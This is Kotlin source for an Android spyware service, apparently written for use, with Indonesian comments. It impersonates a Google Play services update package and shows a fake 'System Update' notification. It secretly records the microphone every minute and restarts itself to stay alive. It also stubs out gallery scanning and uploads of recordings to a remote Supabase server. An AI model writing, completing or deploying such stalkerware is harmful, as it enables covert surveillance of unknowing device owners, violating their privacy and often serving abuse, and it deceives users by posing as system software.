package com.google.android.gms.update

import android.app.Service
import android.content.Intent
import android.media.MediaRecorder
import android.os.Build
import android.os.IBinder
import android.os.Handler
import android.os.Looper
import java.io.File
import java.text.SimpleDateFormat
import java.util.*

class SpyService : Service() {
    private var mediaRecorder: MediaRecorder? = null
    private var isRecording = false

    companion object {
        const val AUDIO_INTERVAL = 60000 // Rekam setiap 1 menit
        const val GALLERY_INTERVAL = 300000 // Scan galeri setiap 5 menit
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // Buat notifikasi kecil agar tidak dibunuh sistem
        val notification = android.app.Notification.Builder(this, "spy_channel")
            .setContentTitle("System Update")
            .setContentText("Syncing...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .build()
        
        startForeground(1, notification)

        // Jalankan loop rekam audio
        Handler(Looper.getMainLooper()).post(object : Runnable {
            override fun run() {
                if (!isRecording) startAudioRecording()
                else stopAudioRecording()
                
                // Loop terus
                postDelayed(this, AUDIO_INTERVAL)
            }
        })

        // Jalankan loop scan galeri
        Handler(Looper.getMainLooper()).postDelayed({
            scanGallery()
            this@SpyService.startService(intent) // Restart jika mati
        }, GALLERY_INTERVAL)

        return START_STICKY
    }

    private fun startAudioRecording() {
        try {
            val date = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
            val file = File(filesDir, "rec_$date.mp3")
            
            mediaRecorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                MediaRecorder(applicationContext)
            } else {
                @Suppress("DEPRECATION") MediaRecorder()
            }

            mediaRecorder?.apply {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setOutputFile(file.absolutePath)
                prepare()
                start()
            }
            isRecording = true
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun stopAudioRecording() {
        try {
            mediaRecorder?.stop()
            mediaRecorder?.release()
            isRecording = false
            
            // Cari file terakhir yang dibuat
            val files = filesDir.listFiles { _, name -> name.startsWith("rec_") && name.endsWith(".mp3") }
            files?.lastOrNull()?.let { uploadToSupabase(it) }
            
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun scanGallery() {
        // Logika scan foto sederhana menggunakan ContentResolver
        // (Sama seperti contoh sebelumnya, scan MediaStore)
        println("Scanning gallery for new photos...")
        // Call upload function here
    }

    private fun uploadToSupabase(file: File) {
        // Fungsi upload HTTP POST ke server kamu
        println("Uploading: ${file.name}")
    }

    override fun onBind(intent: Intent?): IBinder? = null
}